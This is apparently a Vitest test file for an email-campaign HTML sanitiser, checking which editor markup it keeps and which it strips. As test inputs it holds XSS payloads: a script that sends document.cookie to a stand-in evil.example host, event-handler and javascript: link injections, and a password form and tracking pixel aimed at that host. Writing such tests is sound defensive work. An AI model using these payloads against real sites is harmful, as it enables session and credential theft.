import { describe, expect, it } from 'vitest';
import { cleanBody } from '../../../src/modules/campaigns/html.js';

describe('cleanBody', () => {
  describe('keeps what the editor can produce', () => {
    it.each([
      '<p>Hi John,</p><p>just following up.</p>',
      '<p><strong>bold</strong> <em>italic</em> <u>underline</u> <s>struck</s></p>',
      '<h1>Title</h1><h2>Section</h2><h3>Sub</h3>',
      '<ul><li>one</li><li>two</li></ul><ol><li>first</li></ol>',
      '<blockquote>quoted</blockquote>',
      '<p>line one<br />line two</p>',
      '<p style="text-align:center">centered</p>',
    ])('%s', (html) => {
      expect(cleanBody(html).html).toBe(html);
    });

    it('keeps links, and makes them open safely in a new tab', () => {
      const { html } = cleanBody('<p>See <a href="https://example.com/offer">the offer</a></p>');

      expect(html).toBe(
        '<p>See <a href="https://example.com/offer" target="_blank" rel="noopener noreferrer">the offer</a></p>',
      );
    });

    it('keeps mailto links', () => {
      expect(cleanBody('<a href="mailto:ada@example.com">write</a>').html).toContain(
        'href="mailto:ada@example.com"',
      );
    });
  });

  describe('removes anything that could run or load', () => {
    it.each([
      [
        'a script tag and its code',
        '<p>Hi</p><script>fetch("//evil.example/"+document.cookie)</script>',
        'fetch',
      ],
      ['an inline event handler', '<p onclick="steal()">Hi</p>', 'onclick'],
      ['an image with an error handler', '<img src="x" onerror="steal()">Hi', 'onerror'],
      ['a tracking pixel', '<p>Hi</p><img src="https://evil.example/pixel.gif">', '<img'],
      ['an iframe', '<iframe src="https://evil.example"></iframe><p>Hi</p>', 'iframe'],
      [
        'a style block',
        '<style>body{background:url(//evil.example)}</style><p>Hi</p>',
        'evil.example',
      ],
      [
        'a form',
        '<form action="https://evil.example"><input name="password"></form><p>Hi</p>',
        '<form',
      ],
      ['an SVG with a script', '<svg><script>alert(1)</script></svg><p>Hi</p>', 'alert'],
      ['an object', '<object data="evil.swf"></object><p>Hi</p>', '<object'],
      [
        'a meta refresh',
        '<meta http-equiv="refresh" content="0;url=https://evil.example"><p>Hi</p>',
        'refresh',
      ],
      ['a base tag', '<base href="https://evil.example/"><p>Hi</p>', '<base'],
    ])('%s', (_label, dirty, forbidden) => {
      const { html } = cleanBody(dirty);

      expect(html).not.toContain(forbidden);
      expect(html).toContain('Hi');
    });

    it.each([
      'javascript:alert(1)',
      'JaVaScRiPt:alert(1)',
      ' javascript:alert(1)',
      'java\tscript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'vbscript:msgbox(1)',
      '//evil.example/path',
    ])('removes the link target %s', (href) => {
      const { html } = cleanBody(`<a href="${href}">click</a>`);

      expect(html).not.toMatch(/href=/);
      expect(html).toContain('click');
    });

    it('allows only text alignment in a style attribute', () => {
      const { html } = cleanBody(
        '<p style="text-align:right; background:url(https://evil.example/x); position:fixed">Hi</p>',
      );

      expect(html).toBe('<p style="text-align:right">Hi</p>');
    });

    it('removes a style attribute whose alignment value is not a known one', () => {
      expect(cleanBody('<p style="text-align:expression(alert(1))">Hi</p>').html).toBe('<p>Hi</p>');
    });

    it('removes attributes it does not know, such as class, id, and data-*', () => {
      expect(cleanBody('<p class="x" id="y" data-track="z">Hi</p>').html).toBe('<p>Hi</p>');
    });

    it('overrides whatever target and rel a link came with', () => {
      const { html } = cleanBody('<a href="https://example.com" target="_top" rel="opener">x</a>');

      expect(html).toContain('target="_blank"');
      expect(html).toContain('rel="noopener noreferrer"');
      expect(html).not.toContain('_top');
    });

    it('is stable: cleaning its own output changes nothing', () => {
      const once = cleanBody(
        '<p onclick="x()">Hi <a href="https://example.com">there</a><script>y()</script></p>',
      );

      expect(cleanBody(once.html).html).toBe(once.html);
    });
  });

  describe('plain text', () => {
    it('renders paragraphs, lists, and links readably', () => {
      const { text } = cleanBody(
        '<p>Hi John,</p><ul><li>one</li><li>two</li></ul><p>See <a href="https://example.com/x">the offer</a>.</p>',
      );

      expect(text).toBe('Hi John,\n\n * one\n * two\n\nSee the offer [https://example.com/x].');
    });

    it('decodes entities', () => {
      expect(cleanBody('<p>Fish &amp; chips &lt;3 &copy; 2026</p>').text).toBe(
        'Fish & chips <3 © 2026',
      );
    });

    it.each([
      ['an empty string', ''],
      ['only whitespace', '   \n  '],
      ['only empty tags', '<p></p><p><br></p>'],
      ['only a script', '<script>alert(1)</script>'],
      ['only an image', '<img src="https://example.com/a.png">'],
      ['only non-breaking spaces', '<p>&nbsp;&nbsp;</p>'],
    ])('is empty for %s, so the request can be refused', (_label, html) => {
      expect(cleanBody(html).text).toBe('');
    });
  });
});
